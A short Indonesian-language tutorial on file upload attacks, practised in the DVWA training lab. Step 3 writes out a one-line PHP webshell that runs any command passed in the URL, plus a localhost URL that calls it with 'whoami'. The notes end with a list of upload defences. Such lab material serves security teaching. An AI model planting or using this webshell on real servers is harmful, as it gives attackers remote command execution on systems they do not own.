# 📁 File Upload Attack

## Apa itu?
Upload file berbahaya (webshell) ke server untuk mendapatkan akses penuh.

## Analogi
Titip paket berisi BOM di kantor pos tanpa pemeriksaan — paketnya langsung dikirim ke tujuan!

## Praktek di DVWA

### Step 1: Login → Buka File Upload menu
### Step 2: Upload File Biasa
- Upload foto → Berhasil ✅

### Step 3: Upload Webshell
Buat file `shell.php`:
```php
<?php echo system($_GET['cmd']); ?>
```
- Upload `shell.php`
- Akses: `http://localhost:8080/hackable/uploads/shell.php?cmd=whoami`

## Pertahanan
- ✅ **Whitelist extension** — hanya .jpg, .png
- ✅ **Rename uploaded file**
- ✅ **Move to webroot OUTSIDE public access**
- ✅ **Scan with antivirus**
- ✅ **Check file content (magic bytes)**
